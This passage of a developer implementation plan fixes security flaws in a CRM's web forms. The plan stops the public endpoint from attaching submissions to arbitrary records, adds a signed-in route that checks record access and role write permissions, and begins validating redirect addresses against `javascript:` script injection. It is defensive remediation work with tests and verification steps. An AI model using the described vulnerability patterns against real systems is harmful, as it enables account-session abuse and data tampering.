  const answers: Record<string, unknown> = {};
  for (const field of fieldsOf(form)) {
    const value = answerFor(field, payload);
    const key = field.mapping || field.label || field.id;
    if (value !== undefined && key) answers[key] = value;
  }
  return answers;
}

export function formModulesAnswered(data: FormModuleData): FormModule[] {
  return MODULES.filter((module) => Object.keys(data[module]).length > 0);
}
```

(b) `src/lib/repositories/forms-postgres.ts`:
- Add import: `import { formAnswersOnly, splitFormPayloadByModule } from "@/lib/forms/form-answers";`
- Delete the local `function splitFormPayloadByModule(...)` (original lines 737-770).
- Replace the whole `submitPublicForm` written in A2-3 with:

```ts
// Records a submission is attached to. Set only by the signed-in contextual fill
// (submitContextualForm), after lib/server/form-fills.ts has checked the user can open each one.
// The public endpoint never accepts record ids (SEC-4).
export type FormSubmissionLink = { leadId: string | null; opportunityId: string | null; activityId: string | null };

type FormSubmissionWrite = {
  unit: CreateUnitOfWork;
  form: ReturnType<typeof formatFormRecord>;
  tenantId: string;
  payload: Record<string, unknown>;
  opportunityModuleEnabled: boolean;
  link: FormSubmissionLink;
  // Who the writes are attributed to (audit, activity, automations): the signed-in user, or for a
  // public submission the form's default owner / an active user (resolveFormActorId).
  actorId: string | null;
  // "Lead"."createdBy": the signed-in user; null for a public submission.
  leadCreatedBy: string | null;
  // Owner of a task from the form when its lead has none: the signed-in user; none for a public one.
  fallbackTaskOwnerId: string | null;
};

// Everything one submission writes, on the caller's transaction (BE-2); follow-up work goes to
// unit.afterCommit.
async function writeFormSubmission(input: FormSubmissionWrite) {
  const { unit, form, tenantId, payload, link } = input;
  const client = unit.tx;
  const afterCommit = unit.afterCommit;
  const user = { id: "public-form", tenantId };
  const actor = { id: input.actorId ?? "public-form", tenantId };
  const moduleData = splitFormPayloadByModule(form, payload);
  // SEC-4: answers to this form's fields only; never raw payload keys.
  const leadData = moduleData.lead;
  const warnings: string[] = [];
  const text = (value: unknown) => (typeof value === "string" && value.trim() ? value.trim() : null);

  const email = text(leadData.email) ?? text(leadData.Email);
  const phone = text(leadData.phone) ?? text(leadData.Phone);
  let leadId: string | null = link.leadId;
  // A fill on an existing opportunity or activity never makes a new lead.
  const mayCreateLead = !link.leadId && !link.opportunityId && !link.activityId;
  let matchedByEmail = false;
  if (mayCreateLead && email) {
    const existingLead = await queryOne<{ id: string }>('select id from "Lead" where "tenantId" = $1 and email = $2 limit 1', [tenantId, email], client);
    if (existingLead?.id) {
      leadId = existingLead.id;
      matchedByEmail = true;
    }
  }

  const now = new Date().toISOString();
  if (!leadId && mayCreateLead) {
    const objectId = await getObjectId(user, "lead", client);
    const createdLead = await insertReturning<any>("Lead", {
      id: randomUUID(),
      tenantId,
      objectId,
      name: text(leadData.name) ?? text(leadData.Name) ?? "Website Lead",
      email,
      phone,
      company: text(leadData.company),
      source: "FORM",
      // The tenant's first Open status (tenant-configurable, UI/UX plan decision 6).
      status: await resolveLeadStatusForWrite(tenantId, null, null, client),
      score: 0,
      tags: [],
      createdBy: input.leadCreatedBy,
      createdAt: now,
      updatedAt: now,
    }, 'id, name, email, phone, company, source, status, score, tags, "createdBy", "createdAt", "updatedAt", "ownerId"', client);
    leadId = createdLead.id;
    // Answers mapped to the lead's custom fields ("lead.<key>").
    await saveCustomFieldValues(tenantId, "LEAD", createdLead.id, null, moduleData.lead, client, { skipInvalid: true });
    await createFormAuditLog(tenantId, input.actorId, "CREATE", "LEAD", createdLead.id, createdLead, client);
    const distribution = await bestEffortInTransaction(client, "form_lead_distribution", () => distributeRecord(actor, "LEAD", createdLead.id, createdLead, unit));
    const ownerId = distribution?.assignedUserId ?? createdLead.ownerId ?? null;
    const leadWithOwner = { ...createdLead, ownerId, assignedUserId: ownerId };
    await bestEffortInTransaction(client, "form_lead_webhook", () => enqueueWebhookEvent(tenantId, "LEAD_CREATED", leadWithOwner, client));
    afterCommit.push(() => runLeadCreatedAfterCommit(actor, leadWithOwner, { enquiryCall: true }));
  } else if (leadId && matchedByEmail && form.config?.duplicateAction === "UPDATE") {
    // SEC-4: the visitor hasn't proven they own this lead. Only this form's answers are written;
    // status and source never; a phone the lead already has is never replaced (that would redirect
    // the institution's calls and messages). The email is the match key, so it never changes.
    const existing = await queryOne<{ phone: string | null; company: string | null }>(
      'select phone, company from "Lead" where "tenantId" = $1 and id = $2 for update',
      [tenantId, leadId],
      client,
    );
    const updatePayload: Record<string, unknown> = { updatedAt: now };
    const name = text(leadData.name) ?? text(leadData.Name);
    if (name) updatePayload.name = name;
    const company = text(leadData.company);
    if (company) updatePayload.company = company;
    if (phone && !text(existing?.phone)) updatePayload.phone = phone;
    if (Object.keys(updatePayload).length > 1) {
      await updateReturning("Lead", updatePayload, 'where "tenantId" = $1 and id = $2', [tenantId, leadId], "id", client);
    }
    await saveCustomFieldValues(tenantId, "LEAD", leadId, null, moduleData.lead, client, { skipInvalid: true });
  }

  let opportunityId: string | null = link.opportunityId;
  if (!opportunityId) {
    const opportunityResult = input.opportunityModuleEnabled
      ? await createOpportunityFromFormModule({ tenantId, leadId, actorId: input.actorId, data: moduleData.opportunity, unit })
      : {
          id: null as string | null,
          warning: Object.keys(moduleData.opportunity).length
            ? "Opportunities is disabled for this tenant; opportunity data on this form was not saved."
            : undefined,
        };
    opportunityId = opportunityResult.id;
    if (opportunityResult.warning) warnings.push(opportunityResult.warning);
  }

  if (!link.activityId) {
    const activityResult = await createActivityFromFormModule({ tenantId, leadId, opportunityId, actorId: input.actorId, data: moduleData.activity, unit });
    if (activityResult.warning) warnings.push(activityResult.warning);
  }

  await upsertTaskFromFormModule({
    tenantId,
    leadId,
    opportunityId,
    activityId: link.activityId,
    // Read on this transaction, so it sees an owner assigned above.
    ownerId: (await resolveLeadOwnerId(tenantId, leadId, client)) ?? input.fallbackTaskOwnerId,
    actorId: input.actorId,
    data: moduleData.task,
    unit,
  });

  const utmParams = Object.fromEntries(
    Object.entries(payload)
      .filter(([key, value]) => key.startsWith("utm_") && typeof value === "string")
      .map(([key, value]) => [key.slice(0, 50), String(value).slice(0, 200)]),
  );
  await insertReturning("FormSubmission", {
    id: randomUUID(),
    tenantId,
    formId: form.id,
    leadId,
    opportunityId,
    data: { ...formAnswersOnly(form, payload), _modules: moduleData, leadId, opportunityId },
    utmParams: Object.keys(utmParams).length ? utmParams : null,
    ipAddress: null,
    userAgent: null,
    referrer: null,
    status: "PROCESSED",
    spamScore: 0,
    isDuplicate: false,
    duplicateLeadId: null,
    errorMessage: null,
  }, "id", client);

  if (Object.keys(utmParams).length && leadId) {
    const touchLeadId = leadId;
    afterCommit.push(() => recordAttributionTouch(user, {
      recordType: "LEAD",
      recordId: touchLeadId,
      source: typeof utmParams.utm_source === "string" ? utmParams.utm_source : null,
      medium: typeof utmParams.utm_medium === "string" ? utmParams.utm_medium : null,
      campaign: typeof utmParams.utm_campaign === "string" ? utmParams.utm_campaign : null,
      channel: "FORM_SUBMISSION",
      metadata: { formId: form.id },
    }));
  }

  return { success: true, leadId, opportunityId, warnings };
}

async function runAfterCommit(afterCommit: CreateUnitOfWork["afterCommit"]) {
  for (const hook of afterCommit) await hook().catch((error) => console.error("Form submission follow-up failed", error));
}

// Public submit (/f/{id}): unauthenticated. `_context` and every key that isn't a field on the
// form are ignored (SEC-4).
export async function submitPublicForm(identifier: string, payload: Record<string, unknown>) {
  const formRow = await getPublicFormRow(identifier);
  if (!formRow || !formRow.tenantId) throw new Error("FORM_NOT_FOUND");
  const form = formatFormRecord(formRow, 0);
  if (!form.isActive) throw new Error("FORM_INACTIVE");
  const tenantId = formRow.tenantId as string;

  const configuredRateLimit = Number(form.config?.rateLimit) || 10;
  const rateLimitResult = await checkRateLimit({ key: `form-submit:${form.id}`, limit: configuredRateLimit, windowSeconds: 60 * 60 });
  if (!rateLimitResult.allowed) throw new Error("RATE_LIMITED");
  await assertFeatureEnabled(tenantId, "formBuilderEnabled");
  // Read before the transaction: nothing may take a second pooled connection while it holds one.
  const opportunityModuleEnabled = await isFeatureEnabledForTenant(tenantId, "opportunityEnabled");

  const afterCommit: CreateUnitOfWork["afterCommit"] = [];
  const submitted = await withTransaction({ id: "public-form", tenantId }, async (client) => {
    const actorId = await resolveFormActorId(tenantId, formRow, client);
    return writeFormSubmission({
      unit: { tx: client, afterCommit },
      form,
      tenantId,
      payload,
      opportunityModuleEnabled,
      link: { leadId: null, opportunityId: null, activityId: null },
      actorId,
      leadCreatedBy: null,
      fallbackTaskOwnerId: null,
    });
  });
  await runAfterCommit(afterCommit);
  return submitted;
}
```

- `upsertOpportunityFromFormModule` (as changed in A2-3): rename to `createOpportunityFromFormModule`; remove `opportunityId: string | null;` from its input type; delete the block

```ts
  if (input.opportunityId) {
    const updatePayload: Record<string, unknown> = { updatedAt: new Date().toISOString() };
    …
    return { id: input.opportunityId };
  }
```
  (original lines 787-795). Everything else stays as A2-3 left it.
- `upsertActivityFromFormModule` (as changed in A2-3): rename to `createActivityFromFormModule`; remove `activityId: string | null;` from its input type; delete the block that starts `if (input.activityId) {` and ends with `return { id: input.activityId };\n  }` (original lines 858-876, including the "A form can't change a system activity" comment).

(c) `src/components/forms/public-form-renderer.tsx` — delete lines 230-234:

```tsx
            payload._context = {
                leadId: searchParams.get("leadId"),
                opportunityId: searchParams.get("opportunityId"),
                activityId: searchParams.get("activityId"),
            };
```

- [ ] **Step 4: Run tests, expected pass**
  `npx vitest run tests/form-answers.test.ts tests/forms-public-submit.test.ts tests/forms-postgres.test.ts` → all pass (the BE-2 tests from A2-3 still pass: they send no `_context`).

- [ ] **Step 5: Verify**
  - `npx tsc --noEmit -p .` → no errors (no remaining references to `upsertOpportunityFromFormModule`/`upsertActivityFromFormModule`/`queueEnquiryCall` in forms-postgres.ts: `/usr/bin/grep -n "upsertOpportunity\|upsertActivity\|_context" src/lib/repositories/forms-postgres.ts src/components/forms/public-form-renderer.tsx` → no output).
  - `npm run lint:crm` → clean.
  - `npx tsx scripts/form-submit-side-effects-smoke.ts` → passes (unchanged behaviour for normal submissions).

What existing workspaces will notice: forms in "Update existing lead" mode no longer overwrite a lead's phone (they only fill it when empty), status or source; a public form link with `?leadId=…` no longer attaches to that lead (the product never generated such links). Submission records now store only the form's answers (plus UTM and the module split), not every key the browser sent.

---
### Task A2-6: Signed-in route for in-CRM ("contextual") form fills, with record-access checks  (fixes: SEC-4)

**Why:** The contextual forms panel (`src/components/forms/contextual-forms-panel.tsx:497-504`) falls back to the *public* submit with `_context` record ids whenever it has nothing to PATCH (create placements, or opportunity/activity/task answers on a lead page). After A2-5 the public endpoint ignores those ids, so the panel needs its own signed-in route that checks the user may use the form at that placement, can open every linked record, the records belong together, and the role can write the records being created. Answers for a record that already exists keep going through that record's own PATCH (field permissions, history) — the panel already does this.

**Files:**
- Create `src/lib/server/form-fills.ts`.
- Create `src/app/api/form-fills/route.ts` (deliberately **not** under `/api/forms`: `module-access.ts:31` says "filling in forms on a record is always allowed" whatever the Forms level; module write levels of the records are checked instead).
- Modify `src/lib/repositories/forms-postgres.ts`: add `submitContextualForm` after `submitPublicForm` (A2-5 version).
- Modify `src/components/forms/contextual-forms-panel.tsx:498-504`.
- Test: create `tests/form-fills.test.ts`; append one case to `tests/forms-public-submit.test.ts`.

**Interfaces:**
- Consumes: `listAvailableFormsForPlacement(user, placement)` (`forms-postgres.ts:200`), `filterVisibleLeadIds(user, ids)` (`leads-postgres.ts:758`), `getOpportunityForTenant(user, id)` (`opportunities-postgres.ts:525`), `isActivityVisibleForTenant(user, id)` (`activities-postgres.ts:320`), `canUseModule(user, key, "write")` (`src/lib/module-access.ts:77`), `splitFormPayloadByModule`/`formModulesAnswered` (A2-5), `writeFormSubmission`/`FormSubmissionLink` (A2-5).
- Produces: `POST /api/form-fills` body `{ formId: string; placement: "LEAD_DETAIL"|"OPPORTUNITY_DETAIL"|"ACTIVITY_DETAIL"|"LEAD_CREATE"|"OPPORTUNITY_CREATE"; context: { leadId?, opportunityId?, activityId? }; answers: Record<string, unknown> }` → `{ success, leadId, opportunityId, warnings }`; `submitContextualFormForUser(user, input)`; `submitContextualForm(user: { id: string; tenantId: string }, formId: string, payload, link: FormSubmissionLink)`.

- [ ] **Step 1: Write the failing tests** — create `tests/form-fills.test.ts`:

```ts
import { readFileSync } from "node:fs";
import { join } from "node:path";
import { beforeEach, describe, expect, it, vi } from "vitest";

const mocks = vi.hoisted(() => ({
  listAvailableFormsForPlacement: vi.fn(),
  submitContextualForm: vi.fn(),
  filterVisibleLeadIds: vi.fn(),
  getOpportunityForTenant: vi.fn(),
  isActivityVisibleForTenant: vi.fn(),
  queryOne: vi.fn(),
}));
vi.mock("@/lib/repositories/forms-postgres", () => ({
  listAvailableFormsForPlacement: mocks.listAvailableFormsForPlacement,
  submitContextualForm: mocks.submitContextualForm,
}));
vi.mock("@/lib/repositories/leads-postgres", () => ({ filterVisibleLeadIds: mocks.filterVisibleLeadIds }));
vi.mock("@/lib/repositories/opportunities-postgres", () => ({ getOpportunityForTenant: mocks.getOpportunityForTenant }));
vi.mock("@/lib/repositories/activities-postgres", () => ({ isActivityVisibleForTenant: mocks.isActivityVisibleForTenant }));
vi.mock("@/lib/db/query", () => ({ queryOne: mocks.queryOne }));

const FORM = {
  id: "form-1",
  isActive: true,
  config: {
    fields: [
      { id: "f-lead", label: "Name", mapping: "lead.name" },
      { id: "f-opp", label: "Course", mapping: "opportunity.title", sourceModule: "opportunity" },
      { id: "f-act", label: "Notes", mapping: "activity.notes", sourceModule: "activity" },
      { id: "f-task", label: "Follow up", mapping: "task.title", sourceModule: "task" },
    ],
  },
};
const rep = { id: "rep-1", tenantId: "tenant-1", role: { permissions: { modules: {} } } };

beforeEach(() => {
  for (const mock of Object.values(mocks)) mock.mockReset();
  mocks.listAvailableFormsForPlacement.mockResolvedValue([FORM]);
  mocks.submitContextualForm.mockResolvedValue({ success: true, leadId: "lead-1", opportunityId: null, warnings: [] });
  mocks.filterVisibleLeadIds.mockImplementation(async (_user: unknown, ids: string[]) => new Set(ids.filter((id) => id === "lead-1")));
  mocks.getOpportunityForTenant.mockImplementation(async (_user: unknown, id: string) =>
    id === "opp-1" ? { id: "opp-1", leadId: "lead-1" } : id === "opp-other" ? { id: "opp-other", leadId: "lead-2" } : null,
  );
  mocks.isActivityVisibleForTenant.mockResolvedValue(true);
  mocks.queryOne.mockResolvedValue({ leadId: "lead-1", opportunityId: null });
});

describe("submitContextualFormForUser (SEC-4: signed-in contextual form fills)", () => {
  it("creates records linked to a lead the user can open, as the user", async () => {
    const { submitContextualFormForUser } = await import("@/lib/server/form-fills");
    await submitContextualFormForUser(rep, {
      formId: "form-1",
      placement: "LEAD_DETAIL",
      context: { leadId: "lead-1" },
      answers: { "activity.notes": "Asked about fees", "task.title": "Send fee sheet" },
    });
    expect(mocks.listAvailableFormsForPlacement).toHaveBeenCalledWith(rep, "LEAD_DETAIL");
    expect(mocks.submitContextualForm).toHaveBeenCalledWith(
      { id: "rep-1", tenantId: "tenant-1" },
      "form-1",
      { "activity.notes": "Asked about fees", "task.title": "Send fee sheet" },
      { leadId: "lead-1", opportunityId: null, activityId: null },
    );
  });

  it("fills in the lead from the opportunity on an opportunity page", async () => {
    const { submitContextualFormForUser } = await import("@/lib/server/form-fills");
    await submitContextualFormForUser(rep, { formId: "form-1", placement: "OPPORTUNITY_DETAIL", context: { opportunityId: "opp-1" }, answers: { "task.title": "Call" } });
    expect(mocks.submitContextualForm).toHaveBeenCalledWith(expect.anything(), "form-1", expect.anything(), { leadId: "lead-1", opportunityId: "opp-1", activityId: null });
  });

  it("refuses a form that isn't offered to this user at this placement", async () => {
    mocks.listAvailableFormsForPlacement.mockResolvedValue([]);
    const { submitContextualFormForUser } = await import("@/lib/server/form-fills");
    await expect(submitContextualFormForUser(rep, { formId: "form-1", placement: "LEAD_DETAIL", context: { leadId: "lead-1" }, answers: { "task.title": "x" } })).rejects.toThrow("FORM_NOT_AVAILABLE");
    expect(mocks.submitContextualForm).not.toHaveBeenCalled();
  });

  it("refuses a lead the user can't open", async () => {
    const { submitContextualFormForUser } = await import("@/lib/server/form-fills");
    await expect(submitContextualFormForUser(rep, { formId: "form-1", placement: "LEAD_DETAIL", context: { leadId: "lead-2" }, answers: { "task.title": "x" } })).rejects.toThrow("FORM_FILL_RECORD_NOT_FOUND");
    expect(mocks.submitContextualForm).not.toHaveBeenCalled();
  });

  it("refuses an opportunity that belongs to another lead", async () => {
    const { submitContextualFormForUser } = await import("@/lib/server/form-fills");
    await expect(submitContextualFormForUser(rep, { formId: "form-1", placement: "OPPORTUNITY_DETAIL", context: { leadId: "lead-1", opportunityId: "opp-other" }, answers: { "task.title": "x" } })).rejects.toThrow("FORM_FILL_RECORD_MISMATCH");
  });

  it("refuses an activity the user can't open", async () => {
    mocks.isActivityVisibleForTenant.mockResolvedValue(false);
    const { submitContextualFormForUser } = await import("@/lib/server/form-fills");
    await expect(submitContextualFormForUser(rep, { formId: "form-1", placement: "ACTIVITY_DETAIL", context: { activityId: "act-9" }, answers: { "task.title": "x" } })).rejects.toThrow("FORM_FILL_RECORD_NOT_FOUND");
  });

  it("refuses answers about a record that already exists (they are saved by editing that record)", async () => {
    const { submitContextualFormForUser } = await import("@/lib/server/form-fills");
    await expect(submitContextualFormForUser(rep, { formId: "form-1", placement: "LEAD_DETAIL", context: { leadId: "lead-1" }, answers: { "lead.name": "Renamed" } })).rejects.toThrow("FORM_FILL_EDIT_RECORD");
  });

  it("refuses when the role can't write the records the answers create", async () => {
    const readOnlyTasks = { ...rep, role: { permissions: { modules: { tasks: "read" } } } };
    const { submitContextualFormForUser } = await import("@/lib/server/form-fills");
    await expect(submitContextualFormForUser(readOnlyTasks, { formId: "form-1", placement: "LEAD_DETAIL", context: { leadId: "lead-1" }, answers: { "task.title": "x" } })).rejects.toThrow("FORM_FILL_MODULE_WRITE:tasks");
  });

  it("a create placement needs the right to create leads", async () => {
    const noLeads = { ...rep, role: { permissions: { modules: { leads: "read" } } } };
    const { submitContextualFormForUser } = await import("@/lib/server/form-fills");
    await expect(submitContextualFormForUser(noLeads, { formId: "form-1", placement: "LEAD_CREATE", context: {}, answers: { "task.title": "x" } })).rejects.toThrow("FORM_FILL_MODULE_WRITE:leads");
  });

  it("refuses an unknown placement and an empty fill", async () => {
    const { submitContextualFormForUser } = await import("@/lib/server/form-fills");
    await expect(submitContextualFormForUser(rep, { formId: "form-1", placement: "ANYWHERE", context: {}, answers: { "task.title": "x" } })).rejects.toThrow("FORM_FILL_PLACEMENT_INVALID");
    await expect(submitContextualFormForUser(rep, { formId: "form-1", placement: "LEAD_DETAIL", context: { leadId: "lead-1" }, answers: { status: "WON" } })).rejects.toThrow("FORM_FILL_EMPTY");
  });

  it("the in-CRM panel uses the signed-in route, not the public submit", () => {
    const source = readFileSync(join(process.cwd(), "src/components/forms/contextual-forms-panel.tsx"), "utf8");
    expect(source).not.toContain("/submit`");
    expect(source).not.toContain("_context");
    expect(source).toContain('"/form-fills"');
    const route = readFileSync(join(process.cwd(), "src/app/api/form-fills/route.ts"), "utf8");
    expect(route).toMatch(/requireCurrentUser\(request\)/);
  });
});
```

Append to `tests/forms-public-submit.test.ts`:

```ts
describe("submitContextualForm (signed-in fill, records already checked by the caller)", () => {
  it("links new records to the given lead, attributes them to the user and makes no new lead", async () => {
    const { submitContextualForm } = await import("@/lib/repositories/forms-postgres");
    const result = await submitContextualForm({ id: "rep-9", tenantId: "tenant-1" }, "form-1", { "activity.notes": "Asked about fees", "task.title": "Send fee sheet" }, { leadId: "lead-7", opportunityId: null, activityId: null });

    expect(result.leadId).toBe("lead-7");
    expect(db.queryOne.mock.calls.some((call) => String(call[0]).includes('insert into "Lead"'))).toBe(false);
    const activityInsert = db.queryOne.mock.calls.find((call) => String(call[0]).includes('insert into "Activity"'))!;
    expect(activityInsert[1]).toContain("lead-7");
    expect(activityInsert[1]).toContain("rep-9"); // createdBy
    expect(events.indexOf("automation:ACTIVITY_CREATED")).toBeGreaterThan(events.indexOf("commit"));
  });
});
```

- [ ] **Step 2: Run them, expected failure**
  `npx vitest run tests/form-fills.test.ts tests/forms-public-submit.test.ts -t "contextual|SEC-4: signed-in"`
  Expected: FAIL — `Cannot find module '@/lib/server/form-fills'`; `submitContextualForm is not a function`; the panel still contains `/submit\``.

- [ ] **Step 3: Implementation**

(a) `src/lib/repositories/forms-postgres.ts` — after `submitPublicForm`:

```ts
// A signed-in fill of a form shown on a record (contextual forms panel, POST /api/form-fills).
// lib/server/form-fills.ts has already checked that the user may use this form there and can open
// every linked record. The writes are attributed to the user.
export async function submitContextualForm(user: { id: string; tenantId: string }, formId: string, payload: Record<string, unknown>, link: FormSubmissionLink) {
  await assertFeatureEnabled(user.tenantId, "formBuilderEnabled");
  const formRow = await queryOne<any>(
    `select ${FORM_COLUMNS}, "tenantId" from "Form" where id = $1 and "tenantId" = $2 and "deletedAt" is null limit 1`,
    [formId, user.tenantId],
  );
  if (!formRow) throw new Error("FORM_NOT_FOUND");
  const form = formatFormRecord(formRow, 0);
  const opportunityModuleEnabled = await isFeatureEnabledForTenant(user.tenantId, "opportunityEnabled");

  const afterCommit: CreateUnitOfWork["afterCommit"] = [];
  const submitted = await withTransaction(user, (client) =>
    writeFormSubmission({
      unit: { tx: client, afterCommit },
      form,
      tenantId: user.tenantId,
      payload,
      opportunityModuleEnabled,
      link,
      actorId: user.id,
      leadCreatedBy: user.id,
      fallbackTaskOwnerId: user.id,
    }),
  );
  await runAfterCommit(afterCommit);
  return submitted;
}
```

(b) Create `src/lib/server/form-fills.ts`:

```ts
import { queryOne } from "@/lib/db/query";
import { formModulesAnswered, splitFormPayloadByModule, type FormModule } from "@/lib/forms/form-answers";
import { canUseModule } from "@/lib/module-access";
import { isActivityVisibleForTenant } from "@/lib/repositories/activities-postgres";
import { listAvailableFormsForPlacement, submitContextualForm, type FormSubmissionLink } from "@/lib/repositories/forms-postgres";
import { filterVisibleLeadIds } from "@/lib/repositories/leads-postgres";
import { getOpportunityForTenant } from "@/lib/repositories/opportunities-postgres";

// SEC-4: filling in a form on a record inside the CRM. The public submit endpoint no longer takes
// record ids; this signed-in path checks every record the fill attaches to.

export const FORM_FILL_PLACEMENTS = ["LEAD_DETAIL", "OPPORTUNITY_DETAIL", "ACTIVITY_DETAIL", "LEAD_CREATE", "OPPORTUNITY_CREATE"] as const;

// The record module a form's answers create, and the role permission needed to create it.
const MODULE_PERMISSION: Record<FormModule, string> = { lead: "leads", opportunity: "opportunities", activity: "activities", task: "tasks" };

type FormFillUser = {
  id: string;
  tenantId: string | null;
  isTenantAdmin?: boolean | null;
  isPlatformAdmin?: boolean | null;
  role?: { permissions?: any } | string | null;
  permissionTemplates?: Array<{ permissions?: any }> | null;
  [key: string]: unknown;
};

const idOf = (value: unknown) => (typeof value === "string" && value.trim() ? value.trim() : null);

export async function submitContextualFormForUser(
  user: FormFillUser,
  input: { formId: string; placement: string; context: Record<string, unknown>; answers: Record<string, unknown> },
) {
  if (!user.tenantId) throw new Error("TENANT_CONTEXT_REQUIRED");
  const placement = FORM_FILL_PLACEMENTS.find((item) => item === input.placement);
  if (!placement) throw new Error("FORM_FILL_PLACEMENT_INVALID");
  // Same list the panel shows: active, placed here, and visible to this user.
  const form = (await listAvailableFormsForPlacement(user as any, placement)).find((item: any) => item.id === input.formId);
  if (!form) throw new Error("FORM_NOT_AVAILABLE");

  const link: FormSubmissionLink = { leadId: idOf(input.context.leadId), opportunityId: idOf(input.context.opportunityId), activityId: idOf(input.context.activityId) };

  // Every linked record must be one this user can open, and they must belong together.
  if (link.activityId) {
    if (!(await isActivityVisibleForTenant(user as any, link.activityId))) throw new Error("FORM_FILL_RECORD_NOT_FOUND");
    const activity = await queryOne<{ leadId: string | null; opportunityId: string | null }>(
      'select "leadId", "opportunityId" from "Activity" where "tenantId" = $1 and id = $2',
      [user.tenantId, link.activityId],
    );
    if (!activity) throw new Error("FORM_FILL_RECORD_NOT_FOUND");
    if ((link.leadId && activity.leadId !== link.leadId) || (link.opportunityId && activity.opportunityId !== link.opportunityId)) throw new Error("FORM_FILL_RECORD_MISMATCH");
    link.leadId = link.leadId ?? activity.leadId;
    link.opportunityId = link.opportunityId ?? activity.opportunityId;
  }
  if (link.opportunityId) {
    const opportunity = await getOpportunityForTenant(user as any, link.opportunityId);
    if (!opportunity) throw new Error("FORM_FILL_RECORD_NOT_FOUND");
    const parentLeadId = ((opportunity as any).leadId as string | null | undefined) ?? null;
    if (link.leadId && parentLeadId !== link.leadId) throw new Error("FORM_FILL_RECORD_MISMATCH");
    link.leadId = link.leadId ?? parentLeadId;
  }
  if (link.leadId && !(await filterVisibleLeadIds(user as any, [link.leadId])).has(link.leadId)) throw new Error("FORM_FILL_RECORD_NOT_FOUND");

  const answered = formModulesAnswered(splitFormPayloadByModule(form, input.answers));
  if (!answered.length) throw new Error("FORM_FILL_EMPTY");
  // Answers about a record that already exists are saved by that record's own edit (the panel does
  // this), which applies its field permissions and history.
  if ((answered.includes("lead") && link.leadId) || (answered.includes("opportunity") && link.opportunityId) || (answered.includes("activity") && link.activityId)) {
    throw new Error("FORM_FILL_EDIT_RECORD");
  }
  const createsLead = !link.leadId && !link.opportunityId && !link.activityId;
  const needed = new Set<FormModule>(answered);
  if (createsLead) needed.add("lead");
  for (const module of needed) {
    if (!canUseModule(user as any, MODULE_PERMISSION[module], "write")) throw new Error(`FORM_FILL_MODULE_WRITE:${MODULE_PERMISSION[module]}`);
  }

  return submitContextualForm({ id: user.id, tenantId: user.tenantId }, form.id, input.answers, link);
}
```

(c) Create `src/app/api/form-fills/route.ts`:

```ts
import { NextResponse } from "next/server";
import { requireCurrentUser } from "@/lib/server/auth";
import { submitContextualFormForUser } from "@/lib/server/form-fills";
import { badRequest, forbidden, notFound, serverError, unauthorized } from "@/lib/server/http";

// Filling in a form shown on a record inside the CRM (contextual forms panel). Signed in; only for
// records the user can open (SEC-4). Not under /api/forms on purpose: filling in forms on a record
// is allowed whatever the role's Forms level (module-access.ts); the record modules' write levels
// are checked instead.
export async function POST(request: Request) {
  try {
    const user = await requireCurrentUser(request);
    const body = await request.json().catch(() => null);
    const answers = body?.answers;
    if (!body || typeof body.formId !== "string" || typeof body.placement !== "string" || !answers || typeof answers !== "object" || Array.isArray(answers)) {
      return badRequest("formId, placement and answers are required");
    }
    const context = body.context && typeof body.context === "object" && !Array.isArray(body.context) ? body.context : {};
    return NextResponse.json(await submitContextualFormForUser(user, { formId: body.formId, placement: body.placement, context, answers }));
  } catch (error) {
    const message = error instanceof Error ? error.message : "";
    if (message === "UNAUTHORIZED") return unauthorized();
    if (message === "FORM_NOT_AVAILABLE" || message === "FORM_NOT_FOUND" || message === "FORM_FILL_RECORD_NOT_FOUND") return notFound("This form or record isn't available to you.");
    if (message === "FORM_FILL_PLACEMENT_INVALID") return badRequest("This form can't be filled in here.");
    if (message === "FORM_FILL_EMPTY") return badRequest("Answer at least one question.");
    if (message === "FORM_FILL_RECORD_MISMATCH") return badRequest("These records don't belong together.");
    if (message === "FORM_FILL_EDIT_RECORD") return badRequest("Answers about this record are saved by editing the record itself.");
    if (message.startsWith("FORM_FILL_MODULE_WRITE:")) return forbidden("Your role can't add the records this form creates.");
    if (message.startsWith("FEATURE_DISABLED")) return badRequest("Forms is not enabled for this workspace");
    return serverError("Failed to save the form", error);
  }
}
```

(d) `src/components/forms/contextual-forms-panel.tsx` — replace lines 498-504:

```tsx
                const result = await apiFetch<{ warnings?: string[] }>("/form-fills", {
                    method: "POST",
                    body: JSON.stringify({ formId, placement, context, answers: publicPayload }),
                });
```
(`publicPayload` keeps its name to keep the diff small; it holds the answers keyed by mapping/label and by field id.)

- [ ] **Step 4: Run tests, expected pass**
  `npx vitest run tests/form-fills.test.ts tests/forms-public-submit.test.ts` → all pass.

- [ ] **Step 5: Verify**
  - `npx tsc --noEmit -p .` → no errors. `npm run lint:crm` → clean.
  - `npx vitest run tests/admin-only-routes.test.ts tests/command-permissions.test.ts` → pass (no route-list drift).
  - Manual (dev server): on a lead page open a form that has a task field → submit → toast "Saved successfully!" and the task appears on the lead; DevTools Network shows `POST /api/form-fills` (200) and no call to `/api/public/forms/…/submit`.

What existing workspaces will notice: nothing visible for permitted users. A rep whose role has Tasks/Activities/Opportunities at "read" can no longer create those records through a contextual form (they could before, through the public endpoint). A partner can only fill contextual forms on records they can open.

---
### Task A2-7: A form's redirect address must be https  (fixes: SEC-2 — stored XSS / open redirect)

**Why:** `redirectUrl` is stored as typed and the public renderer does `window.location.href = config.redirectUrl` on the CRM's own origin, so `javascript:…` runs script with the visitor's (often an admin's) session. Validate on every path that makes a redirect live (direct save, publish of a draft, version restore → publish), check again in the renderer, and blank existing bad values with a migration. Draft autosave keeps whatever is being typed (a draft is never public and is re-validated at publish), so typing "h-t-t-p-s…" doesn't fail every keystroke.

**Files:**
- Create `src/lib/forms/redirect-url.ts` (pure; usable in the browser).
- Modify `src/lib/repositories/forms-postgres.ts`: `updateFormForTenant` line 334 and the `hasConfig` merge at lines 356-360; `publishFormForTenant` after line 442 (`const content = …`).
- Modify `src/components/forms/public-form-renderer.tsx:246-250`.
- Modify `src/components/forms/form-editor.tsx:1348-1356` (inline hint).
- Modify `src/lib/server/http.ts` — add one mapping in `serverError` next to `ITEM_OWNER_OR_ADMIN` (line 210). `formRouteError` (`src/lib/server/form-route-errors.ts:14`) and `api/forms/[id]/route.ts` both fall back to `serverError`, so all form routes get it.
- Create migration `migrations/0153_form_redirect_https.sql`.
- Test: create `tests/form-redirect-url.test.ts`; append to `tests/forms-postgres.test.ts`.

**Interfaces:**
